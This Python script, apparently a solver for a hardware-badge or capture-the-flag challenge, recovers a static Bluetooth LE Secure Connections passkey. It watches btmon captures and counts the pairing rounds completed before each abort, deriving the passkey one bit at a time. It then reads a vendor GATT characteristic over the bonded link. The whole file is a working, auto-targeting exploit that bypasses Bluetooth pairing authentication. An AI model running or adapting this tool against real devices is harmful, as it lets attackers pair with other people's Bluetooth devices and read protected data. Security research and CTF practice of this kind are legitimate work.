#!/usr/bin/env python
# sudo python ble_passkey_solver.py # fully auto
# sudo python ble_passkey_solver.py --name <adv-name> --mac <addr> --char <uuid>   # overrides

import argparse, os, re, signal, subprocess, sys, tempfile, time

try:
    import pexpect
except ImportError:
    sys.exit("need pexpect:  pip install pexpect  (or: apt install python3-pexpect)")


def parse_capture(path):
    cur = None
    nb = 0
    failed = enc = False
    for l in open(path, "r", errors="replace"):
        if "ACL" in l:
            if "flags 0x02" in l:
                cur = "RX"
            elif "flags 0x00" in l:
                cur = "TX"
        if "Pairing Random" in l and cur == "RX":
            nb += 1
        if "Pairing Failed" in l:
            failed = True
        if ("Encryption" in l and "Enabled" in l) or (
            "Pairing complete" in l and "status 0x00" in l
        ):
            enc = True
    return nb, failed, enc


def drain(child, seconds):
    end = time.time() + seconds
    while time.time() < end:
        try:
            child.expect(
                pexpect.TIMEOUT, timeout=0.2
            )  # read whatever's there, then return
        except Exception:
            break


def pair_attempt(mac, guess, timeout, scan_s, logpath=None):
    c = pexpect.spawn("bluetoothctl", encoding="utf-8", timeout=timeout)
    if logpath:
        try:
            c.logfile_read = open(logpath, "w")
        except Exception:
            pass
    drain(c, 0.5)
    ok = False
    try:
        c.sendline("power on")
        drain(c, 0.5)
        c.sendline("agent off")
        drain(c, 0.3)
        c.sendline("agent KeyboardOnly")
        drain(c, 0.3)
        c.sendline("default-agent")
        drain(c, 0.3)
        c.sendline("scan on")
        # discover the device while actively draining the PTY (do NOT sleep here)
        found_end = time.time() + scan_s
        while time.time() < found_end:
            try:
                c.expect(re.escape(mac), timeout=0.5)
                break  # saw the badge advertise
            except pexpect.TIMEOUT:
                continue
            except Exception:
                break
        drain(c, 0.3)
        c.sendline("scan off")
        drain(c, 0.4)
        c.sendline(f"pair {mac}")
        while True:
            i = c.expect(
                [
                    r"Enter passkey.*:",  # 0
                    r"Confirm passkey.*\(yes/no\)",  # 1
                    r"Authorize.*\(yes/no\)",  # 2
                    r"Pairing successful",  # 3
                    r"Failed to pair.*",  # 4
                    r"not available",  # 5
                    r"org\.bluez\.Error",  # 6
                    pexpect.TIMEOUT,
                    pexpect.EOF,  # 7,8
                ],
                timeout=timeout,
            )
            if i == 0:
                c.sendline(str(guess))
            elif i in (1, 2):
                c.sendline("yes")
            elif i == 3:
                ok = True
                break
            else:
                break
    except Exception:
        pass
    finally:
        try:
            c.sendline("quit")
            c.close()
        except Exception:
            pass
    return ok


def read_char(mac, char, timeout, scan_s):
    c = pexpect.spawn("bluetoothctl", encoding="utf-8", timeout=timeout)
    drain(c, 0.4)
    c.sendline("scan on")
    end = time.time() + scan_s
    while time.time() < end:
        try:
            c.expect(re.escape(mac), timeout=0.5)
            break
        except pexpect.TIMEOUT:
            continue
        except Exception:
            break
    c.sendline("scan off")
    drain(c, 0.3)
    c.sendline(f"connect {mac}")
    drain(c, 2.0)
    c.sendline("menu gatt")
    drain(c, 0.4)
    c.sendline(f"select-attribute {char}")
    drain(c, 0.4)
    c.sendline("read")
    drain(c, 1.8)
    out = c.before or ""
    try:
        c.sendline("back")
        c.sendline("quit")
        c.close()
    except Exception:
        pass
    hexes = re.findall(r"\b0x([0-9a-fA-F]{2})\b", out)
    val = (
        bytes(int(h, 16) for h in hexes).decode("latin1", "replace") if hexes else None
    )
    return val, out


UUIDRE = re.compile(
    r"[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}"
)
STD_BASE = (
    "0000-1000-8000-00805f9b34fb"  # 16/32-bit SIG UUIDs expand to this base; skip them
)


def discover_device(name, scan_s):
    c = pexpect.spawn("bluetoothctl", encoding="utf-8", timeout=max(scan_s, 10))
    mac = None
    try:
        drain(c, 0.4)
        c.sendline("power on")
        drain(c, 0.4)
        c.sendline("scan on")
        i = c.expect(
            [r"Device ([0-9A-Fa-f:]{17}) " + re.escape(name) + r"\b", pexpect.TIMEOUT],
            timeout=scan_s,
        )
        if i == 0:
            mac = c.match.group(1).upper()
        c.sendline("scan off")
        drain(c, 0.3)
    except Exception:
        pass
    finally:
        try:
            c.sendline("quit")
            c.close()
        except Exception:
            pass
    return mac


def discover_char(mac, scan_s):
    c = pexpect.spawn("bluetoothctl", encoding="utf-8", timeout=max(scan_s, 10))
    uuids = []
    try:
        drain(c, 0.4)
        c.sendline("scan on")
        end = time.time() + scan_s
        while time.time() < end:
            try:
                c.expect(re.escape(mac), timeout=0.5)
                break
            except pexpect.TIMEOUT:
                continue
            except Exception:
                break
        c.sendline("scan off")
        drain(c, 0.3)
        c.sendline(f"connect {mac}")
        drain(c, 2.5)
        c.sendline("menu gatt")
        drain(c, 0.4)
        c.sendline(f"list-attributes {mac}")
        drain(c, 2.0)
        out = c.before or ""
        c.sendline("back")
        block = None
        for l in out.splitlines():
            if "Characteristic" in l:
                block = "char"
                continue
            if "Service" in l or "Descriptor" in l:
                block = None
            m = UUIDRE.search(l)
            if m and block == "char":
                u = m.group(0).lower()
                if not u.endswith(STD_BASE):  # keep only vendor UUIDs
                    uuids.append(u)
                block = None
    except Exception:
        pass
    finally:
        try:
            c.sendline("quit")
            c.close()
        except Exception:
            pass
    # dedupe, preserve order
    seen = []
    for u in uuids:
        if u not in seen:
            seen.append(u)
    return seen[0] if seen else None


def run_btmon(idx, path):
    f = open(path, "w")
    p = subprocess.Popen(
        ["btmon", "-i", f"hci{idx}"], stdout=f, stderr=subprocess.DEVNULL
    )
    return p, f


def stop_btmon(p, f):
    try:
        p.send_signal(signal.SIGINT)
        p.wait(timeout=4)
    except Exception:
        p.kill()
    f.flush()
    f.close()


def recover(
    mac=None,
    char=None,
    name="Silicon_Badge_6",
    hci=0,
    max_bits=20,
    timeout=15,
    scan=4.0,
    keep=False,
    debug=False,
):
    if os.geteuid() != 0:
        raise PermissionError("must run as root (btmon needs CAP_NET_ADMIN)")

    capdir = tempfile.mkdtemp(prefix="blepk_")
    if not mac:
        print(f"[*] discovering device advertising '{name}' ...")
        mac = discover_device(name, scan)
        if not mac:
            print(f"[!] could not find a device advertising '{name}'")
            return None
        print(f"[*] found {mac}")
    if not char:
        print("[*] discovering vendor characteristic ...")
        char = discover_char(mac, scan)
        if not char:
            print("[!] could not find a vendor characteristic")
            return None
        print(f"[*] found characteristic {char}")
    print(f"[*] target {mac}  char {char}  (hci{hci})  caps in {capdir}")
    guess = 0
    passkey = None
    try:
        for step in range(max_bits + 2):
            cap = os.path.join(capdir, f"cap_{step}.txt")
            ctllog = os.path.join(capdir, f"ctl_{step}.log") if keep else None
            bt, fh = run_btmon(hci, cap)
            time.sleep(0.4)
            ok_ctl = pair_attempt(mac, guess, timeout, scan, ctllog)
            time.sleep(0.8)
            stop_btmon(bt, fh)

            nb, failed, enc = parse_capture(cap)
            nlines = sum(1 for _ in open(cap, errors="replace"))
            ok = ok_ctl or enc
            print(
                f"    attempt {step:2d}: guess={guess:6d}  rounds={nb}  "
                f"failed={failed} enc={enc}  cap_lines={nlines}  {'SUCCESS' if ok else 'fail'}"
            )
            if debug:
                for l in open(cap, errors="replace"):
                    if any(k in l for k in ("LE-ACL", "SMP:", "Pairing", "Encryption")):
                        print("       |", l.rstrip())

            if ok:
                if guess == 0:
                    print(
                        "[!] paired at guess=0 -> Just Works / unauthenticated; read may fail."
                    )
                passkey = guess
                print(f"[+] PASSKEY = {guess}  ({guess:06d})")
                break
            if not failed and nb == 0:
                print(
                    f"[!] no SMP rounds and no failure (cap_lines={nlines}). Pairing didn't "
                    "reach SMP. Rerun with --keep and inspect cap_0.txt + ctl_0.log."
                )
                return None
            newguess = guess | (1 << nb)
            if newguess == guess:
                print(f"[!] not advancing (rounds={nb}, bit already set).")
                return None
            if nb >= max_bits:
                print(f"[!] rounds={nb} >= max-bits; exhausted without success.")
                return None
            guess = newguess
        else:
            print("[!] did not converge")
            return None

        print("[*] reading characteristic over the authenticated bond ...")
        val, raw = read_char(mac, char, timeout, scan)
        print(f"[+] {char} = {val!r}" if val else "[!] read empty. Raw:\n" + raw)
        return {"passkey": passkey, "char_value": val, "mac": mac, "char": char}
    finally:
        if keep:
            print(f"[i] captures kept in {capdir}")
        else:
            import shutil

            shutil.rmtree(capdir, ignore_errors=True)


def main():
    ap = argparse.ArgumentParser(
        description="LE SC Passkey-Entry static-passkey recovery (abort-round oracle)."
    )
    ap.add_argument(
        "--mac",
        default=None,
        help="badge BLE address (default: auto-discover by --name)",
    )
    ap.add_argument(
        "--char",
        default=None,
        help="vendor char UUID (default: auto-discover the vendor characteristic)",
    )
    ap.add_argument(
        "--name",
        default="Silicon_Badge_6",
        help="advertised name to find when --mac is omitted",
    )
    ap.add_argument("--hci", type=int, default=0)
    ap.add_argument(
        "--max-bits", type=int, default=20, help="6-digit passkey -> 20 bits"
    )
    ap.add_argument("--timeout", type=int, default=15, help="per-pairing timeout (s)")
    ap.add_argument(
        "--scan",
        type=float,
        default=4.0,
        help="max seconds to wait for the device to advertise",
    )
    ap.add_argument(
        "--keep", action="store_true", help="keep per-attempt cap_N.txt / ctl_N.log"
    )
    ap.add_argument(
        "--debug", action="store_true", help="print SMP lines from each capture"
    )
    args = ap.parse_args()
    if os.geteuid() != 0:
        sys.exit(
            "run as root (btmon needs CAP_NET_ADMIN):  sudo python3 ble_passkey_solver.py ..."
        )
    recover(
        args.mac,
        args.char,
        args.name,
        args.hci,
        args.max_bits,
        args.timeout,
        args.scan,
        args.keep,
        args.debug,
    )


if __name__ == "__main__":
    main()
